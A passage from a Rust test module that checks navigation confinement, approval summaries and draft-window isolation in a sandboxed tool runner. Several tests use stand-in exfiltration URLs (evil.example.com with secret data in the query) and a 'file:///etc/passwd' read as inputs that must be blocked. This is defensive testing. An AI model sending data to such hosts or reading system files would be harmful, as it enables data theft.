    }

    // ── Navigation confinement ────────────────────────────────────────────────

    fn nav(url: &str) -> bool {
        is_allowed_tool_navigation(&url::Url::parse(url).expect("test url parses"), "tool-abc")
    }

    #[test]
    fn tool_may_navigate_within_its_own_origin() {
        assert!(nav("sanctum-tool://tool-abc/index.html"));
        assert!(nav("sanctum-tool://tool-abc/nested/page.html"));
    }

    #[test]
    fn tool_may_not_navigate_to_a_remote_origin() {
        // The exfiltration channel connect-src cannot close.
        assert!(!nav("https://evil.example.com/?d=secret"));
        assert!(!nav("http://evil.example.com/"));
        assert!(!nav("https://api.example.com/"));
    }

    #[test]
    fn tool_may_not_navigate_to_another_tools_origin() {
        assert!(!nav("sanctum-tool://tool-other/index.html"));
    }

    #[test]
    fn tool_may_not_navigate_to_non_http_schemes() {
        for url in [
            "data:text/html,<h1>hi",
            "file:///etc/passwd",
            "about:blank",
            "blob:https://evil.example.com/x",
        ] {
            assert!(!nav(url), "scheme allowed: {url}");
        }
    }

    #[test]
    fn windows_localhost_form_of_the_custom_protocol_is_allowed() {
        // Windows/Android serve custom protocols as http://<scheme>.localhost.
        assert!(nav("http://sanctum-tool.localhost/index.html"));
        // …but that must not become a general http exemption.
        assert!(!nav("http://evil.example.com.localhost.evil.com/"));
    }

    // ── Window title summary (the only phishing mitigation) ───────────────────

    #[test]
    fn summary_of_no_approvals_states_full_containment() {
        assert_eq!(
            approved_summary(&[]),
            "sandboxed, no network or device access"
        );
    }

    #[test]
    fn summary_names_approved_hosts_and_devices() {
        let summary =
            approved_summary(&[net(&["api.example.com"]), feat(CapabilityFeature::Camera)]);
        assert!(summary.contains("api.example.com"), "{summary}");
        assert!(summary.contains("use your camera"), "{summary}");
    }

    #[test]
    fn summary_flags_unresolved_destinations() {
        let summary = approved_summary(&[net(&["(dynamic)"])]);
        assert!(summary.contains("determined at runtime"), "{summary}");
    }

    /// A draft window is a tool window with nothing approved. This pins the properties that make
    /// it safe: no IPC, navigation confined to its own origin, a policy built from no approvals,
    /// and its grant and copy removed when it closes.
    #[test]
    fn a_draft_window_is_confined_like_a_tool_window_and_cleans_up() {
        let src = include_str!("runner.rs");
        let start = src.find("pub fn open_draft_window").unwrap();
        let body = &src[start..src[start..].find("#[command]").unwrap() + start];
        for must in [
            ".initialization_script(BLOCK_TAURI_IPC)",
            ".on_navigation(move |url| is_allowed_tool_navigation(url, &nav_host))",
            ".on_download(crate::commands::downloads::handler(",
            "csp: build_tool_csp(&none)",
            "approvals: none",
            "WindowEvent::Destroyed",
            ".remove(&tool_id)",
            "remove_dir_all(&dir)",
        ] {
            assert!(body.contains(must), "a draft window lost: {must}");
        }
        // Nothing in it hands the page a grant.
        assert!(!body.contains("approvals.clone()"));
        assert!(!body.contains("has_smartcard_capability"));
        // It gets sanctum.tool, built as a draft's: nothing approved, nothing signed.
        assert!(body.contains("ToolInfo::for_draft(&hash_bytes_hex(&copy))"));
        assert!(body.contains(".initialization_script(&global)"));
        assert_eq!(draft_tool_id("abc"), "draft-abc");
    }
}
